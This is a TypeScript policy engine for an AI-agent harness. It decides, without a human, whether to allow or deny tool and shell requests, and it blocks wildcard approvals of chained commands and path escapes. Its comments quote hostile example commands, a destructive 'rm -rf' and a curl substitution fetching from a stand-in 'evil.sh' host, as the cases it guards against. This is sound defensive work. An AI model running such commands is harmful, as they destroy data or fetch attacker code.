/**
 * The policy engine — answering without a human (ch. 9 §9.6).
 *
 * Two jobs, kept separate on purpose:
 *
 *   1. **Decide intent.** "Is this an allow or a deny?" — that is this module.
 *   2. **Bind to a native option.** The harness's own option ids
 *      (`allow_once`, a UUID, `acceptEdits`) are the adapter's business, so the
 *      *router* maps a decision onto a concrete `AttentionOption` via
 *      `bindOutcome()` below.
 *
 * Rules are **deny-by-default**: no match + no human + no timeout = deny.
 *
 * Conflict resolution is **most-restrictive-wins**, not first-match-wins: a
 * later blanket `allow` cannot quietly override an earlier `rm -rf *` deny.
 * Order in the file therefore does not matter for safety, which is a property
 * worth having in a file that grants autonomy.
 */

import type {
  AttentionOption,
  AttentionOptionKind,
  AttentionOutcome,
  AttentionRequest,
  Decision,
  PolicyIntent,
} from '@dirijen/protocol';
import { AdapterInvalidError, isRecord, never } from '@dirijen/protocol';

export type PolicyAction =
  | 'allow_once'
  | 'allow_always'
  | 'reject_once'
  | 'reject_always'
  | 'abort'
  | 'defer';

export const POLICY_ACTIONS: readonly PolicyAction[] = [
  'allow_once',
  'allow_always',
  'reject_once',
  'reject_always',
  'abort',
  'defer',
];

/** Higher number = more restrictive. Used to resolve conflicts. */
const RESTRICTIVENESS: Readonly<Record<PolicyAction, number>> = {
  defer: 0,
  allow_always: 1,
  allow_once: 2,
  reject_once: 3,
  reject_always: 4,
  abort: 5,
};

export interface PolicyMatch {
  agent?: string;
  kind?: string;
  tool?: string;
  command?: string;
  path?: string;
  /** Scopes a rule to one session: how "allow for this session" is enforced. */
  sessionId?: string;
}

export interface PolicyRule {
  match: PolicyMatch;
  action: PolicyAction;
  /** Where it came from, for `explain()`. */
  source: string;
  index: number;
}

export interface PolicyEngine {
  add(raw: unknown[], source?: string): number;
  isEmpty(): boolean;
  rules(): readonly PolicyRule[];
  explain(intent: PolicyIntent): Decision;
  /** Drop every rule scoped to one session (its "allow for this session" grants). Returns how many. */
  forgetSession(sessionId: string): number;
}

/** `*` = any run of characters, `?` = one. Anchored. */
export function globToRegExp(glob: string): RegExp {
  const source = [...glob].map((ch) => (ch === '*' ? '.*' : ch === '?' ? '.' : RegExp.escape(ch))).join('');
  return new RegExp(`^${source}$`);
}

export interface GlobMatcher {
  test(value: string): boolean;
}

const SAFE_BUN_GLOB_PATTERN = /^[A-Za-z0-9 _.,:;=+@%#&$|<>'"/?-]+$/;
const SAFE_BUN_GLOB_VALUE = /^[A-Za-z0-9 _.,:;=+@%#&$|<>'"-]+$/;

function escapeBunGlobLiterals(glob: string): string {
  return [...glob].map((ch) => (ch === '*' || ch === '?' ? ch : `\\${ch}`)).join('');
}

/**
 * Compile a policy glob once.
 *
 * Bun.Glob is the fast path for flat command/tool/agent strings. It treats `/`
 * as a path separator and brackets/braces as glob syntax, so path-like or
 * exotic values fall back to the anchored RegExp.escape compiler above. Both
 * paths share the same `*`/`?` contract and are covered by the policy tests.
 */
export function compileGlobMatcher(pattern: string): GlobMatcher {
  const regex = globToRegExp(pattern);
  if (!SAFE_BUN_GLOB_PATTERN.test(pattern)) return { test: (value) => regex.test(value) };
  const bunGlob = new Bun.Glob(escapeBunGlobLiterals(pattern));
  return {
    test: (value) => (SAFE_BUN_GLOB_VALUE.test(value) ? bunGlob.match(value) : regex.test(value)),
  };
}

const isGlob = (pattern: string): boolean => pattern.includes('*') || pattern.includes('?');

type FieldMatcher = (value: string | undefined) => boolean;

const MATCH_ALL: FieldMatcher = () => true;

/** Compile a match field predicate once at rule-load time so `explain()` stays allocation-free. */
function compileFieldMatcher(pattern: string | undefined): FieldMatcher {
  if (pattern === undefined || pattern === '*' || pattern === '') return MATCH_ALL;
  if (isGlob(pattern)) {
    const matcher = compileGlobMatcher(pattern);
    return (value) => value !== undefined && matcher.test(value);
  }
  return (value) => value === pattern;
}

const MATCH_FIELDS = ['agent', 'kind', 'tool', 'command', 'path', 'sessionId'] as const;
type CompiledMatchers = Record<(typeof MATCH_FIELDS)[number], FieldMatcher>;

interface CompiledRule {
  rule: PolicyRule;
  matchers: CompiledMatchers;
}

function compileMatchers(match: PolicyMatch): CompiledMatchers {
  return {
    agent: compileFieldMatcher(match.agent),
    kind: compileFieldMatcher(match.kind),
    tool: compileFieldMatcher(match.tool),
    command: compileFieldMatcher(match.command),
    path: compileFieldMatcher(match.path),
    sessionId: compileFieldMatcher(match.sessionId),
  };
}

/**
 * Shell syntax that can chain, substitute or redirect. A command containing any
 * of these is not "one command", so `git *` must not approve
 * `git status; rm -rf ~` or `git $(curl evil.sh)`.
 */
const SHELL_COMPOUND = /[;&|`$<>\n\r\\(){}]/;

/** A path that walks out of wherever its glob was meant to confine it. */
const PATH_ESCAPE = /(^|[\\/])\.\.([\\/]|$)|\0/;

export const isCompoundCommand = (command: string): boolean => SHELL_COMPOUND.test(command);
export const isEscapingPath = (path: string): boolean => PATH_ESCAPE.test(path);

const PERMISSIVE: ReadonlySet<PolicyAction> = new Set(['allow_once', 'allow_always']);

/**
 * Why a permissive wildcard rule may not grant this intent, or null if it may.
 *
 * Asymmetric on purpose: a DENY glob is allowed to over-match (failing closed is
 * the safe direction), but an ALLOW glob must never stretch over a compound
 * command or an escaping path. Only an exact, literal pattern — the user wrote out
 * that whole string — may approve one.
 */
const isWildcardMatcher = (pattern: string | undefined): boolean =>
  pattern === undefined || pattern === '' || pattern === '*' || isGlob(pattern);

const wildcardRefusal = (rule: PolicyRule, intent: PolicyIntent): string | null => {
  if (!PERMISSIVE.has(rule.action)) return null;
  const { command, path } = rule.match;
  if (intent.command !== undefined && isWildcardMatcher(command) && isCompoundCommand(intent.command)) {
    return `command contains shell chaining/substitution/redirection; wildcard rule ${rule.index} cannot allow it`;
  }
  if (intent.path !== undefined && isWildcardMatcher(path) && isEscapingPath(intent.path)) {
    return `path contains '..' or NUL; wildcard rule ${rule.index} cannot allow it`;
  }
  return null;
};

const fieldsMatch = (entry: CompiledRule, intent: PolicyIntent): boolean => {
  const { matchers } = entry;
  return (
    matchers.agent(intent.agent) &&
    matchers.kind(intent.kind) &&
    matchers.tool(intent.tool) &&
    matchers.command(intent.command) &&
    matchers.path(intent.path) &&
    matchers.sessionId(intent.sessionId)
  );
};

const ruleMatches = (entry: CompiledRule, intent: PolicyIntent): boolean =>
  fieldsMatch(entry, intent) && wildcardRefusal(entry.rule, intent) === null;

const describeMatch = (match: PolicyMatch): string =>
  Object.entries(match)
    .map(([k, v]) => `${k}=${v ?? '*'}`)
    .join(' ') || '*';

function coerceRule(raw: unknown, source: string, index: number): CompiledRule {
  if (!isRecord(raw)) {
    throw new AdapterInvalidError(`${source}[${index}]`, 'a rule must be an object');
  }
  const action = String(raw['action'] ?? '');
  if (!POLICY_ACTIONS.includes(action as PolicyAction)) {
    throw new AdapterInvalidError(
      `${source}[${index}].action`,
      `unknown action '${action}' (expected one of ${POLICY_ACTIONS.join(', ')})`,
    );
  }
  const matchRaw = raw['match'];
  const match: PolicyMatch = {};
  if (matchRaw !== undefined) {
    if (!isRecord(matchRaw)) {
      throw new AdapterInvalidError(`${source}[${index}].match`, 'must be an object');
    }
    for (const [key, value] of Object.entries(matchRaw)) {
      if (!(MATCH_FIELDS as readonly string[]).includes(key)) {
        throw new AdapterInvalidError(
          `${source}[${index}].match.${key}`,
          `unknown match field (expected ${MATCH_FIELDS.join(', ')})`,
        );
      }
      match[key as keyof PolicyMatch] = String(value);
    }
  }
  const rule: PolicyRule = { match, action: action as PolicyAction, source, index };
  return { rule, matchers: compileMatchers(match) };
}

export function createPolicy(): PolicyEngine {
  const entries: CompiledRule[] = [];

  const appendRules = (raw: unknown[], source: string): number => {
    const start = entries.length;
    for (const [i, entry] of raw.entries()) entries.push(coerceRule(entry, source, start + i));
    return raw.length;
  };

  const engine: PolicyEngine = {
    add(raw, source = 'inline') {
      return appendRules(raw, source);
    },

    isEmpty: () => entries.length === 0,
    rules: () => entries.map((entry) => entry.rule),

    forgetSession(sessionId) {
      let removed = 0;
      for (let i = entries.length - 1; i >= 0; i -= 1) {
        if (entries[i]?.rule.match.sessionId === sessionId) {
          entries.splice(i, 1);
          removed += 1;
        }
      }
      return removed;
    },

    explain(intent) {
      const matched = entries.filter((entry) => ruleMatches(entry, intent)).map((entry) => entry.rule);
      if (matched.length === 0) {
        const refused = entries
          .filter((entry) => fieldsMatch(entry, intent))
          .map((entry) => wildcardRefusal(entry.rule, intent))
          .filter((why): why is string => why !== null);
        return {
          action: 'reject_once',
          rule: null,
          reason:
            refused.length > 0
              ? `deny-by-default: ${refused.join('; ')}.`
              : 'no policy rule matched — deny-by-default (ch. 9 §9.6). Nothing is authorised without a human, a rule, or a timeout.',
        };
      }
      const winner = matched.reduce((best, rule) =>
        RESTRICTIVENESS[rule.action] > RESTRICTIVENESS[best.action] ? rule : best,
      );
      return {
        action: winner.action,
        rule: {
          source: 'policy',
          index: winner.index,
          match: describeMatch(winner.match),
        },
        reason:
          matched.length > 1
            ? `${matched.length} rules matched; the most restrictive won (${winner.action}).`
            : `rule ${winner.index} matched (${describeMatch(winner.match)}) -> ${winner.action}.`,
      };
    },
  };

  return engine;
}

const ACTION_TO_OPTION_KIND: Readonly<Record<PolicyAction, AttentionOptionKind>> = {
  allow_once: 'allow_once',
  allow_always: 'allow_always',
  reject_once: 'reject_once',
  reject_always: 'reject_always',
  abort: 'reject_once',
  defer: 'other',
};

/**
 * Turn a decision into a concrete outcome, using the harness's own option ids
 * (ch. 9 §9.2 — the protocol's option vocabulary, preserved verbatim).
 *
 * `abort` never silently proceeds: it cancels the turn, which is the right
 * answer for an exhausted quota.
 */
export function bindOutcome(action: PolicyAction, request?: AttentionRequest): AttentionOutcome {
  if (action === 'defer') return { type: 'deferred' };
  if (action === 'abort') return { type: 'cancelled' };

  const options: AttentionOption[] = request?.options ?? [];
  const preferred = ACTION_TO_OPTION_KIND[action];
  const exact = options.find((option) => option.kind === preferred);
  if (exact) return { type: 'selected', optionId: exact.id };

  if (action.startsWith('allow')) {
    const fallback =
      options.find((o) => o.kind === 'allow_once') ?? options.find((o) => o.kind === 'allow_always');
    if (fallback) return { type: 'selected', optionId: fallback.id };
    return { type: 'approved' };
  }

  const fallback =
    options.find((o) => o.kind === 'reject_once') ?? options.find((o) => o.kind === 'reject_always');
  if (fallback) return { type: 'selected', optionId: fallback.id };
  return { type: 'rejected' };
}

/** Map the caller's `onNoAnswer` onto the same vocabulary. */
export function noAnswerOutcome(
  onNoAnswer: 'deny' | 'cancel' | 'defer' | 'allow_once',
  request?: AttentionRequest,
): AttentionOutcome {
  switch (onNoAnswer) {
    case 'deny':
      return bindOutcome('reject_once', request);
    case 'cancel':
      return { type: 'cancelled' };
    case 'defer':
      return { type: 'deferred' };
    case 'allow_once':
      return bindOutcome('allow_once', request);
    default:
      return never(onNoAnswer, 'unhandled no-answer policy');
  }
}

/** Extract an intent from a request, for matching. */
export function intentFrom(
  request: AttentionRequest,
  extra: { agent?: string; tool?: string; command?: string; path?: string } = {},
): PolicyIntent {
  return {
    sessionId: request.sessionId,
    ...(extra.agent !== undefined ? { agent: extra.agent } : {}),
    kind: request.kind,
    ...(extra.tool !== undefined ? { tool: extra.tool } : {}),
    ...(extra.command !== undefined ? { command: extra.command } : {}),
    ...(extra.path !== undefined ? { path: extra.path } : {}),
  };
}
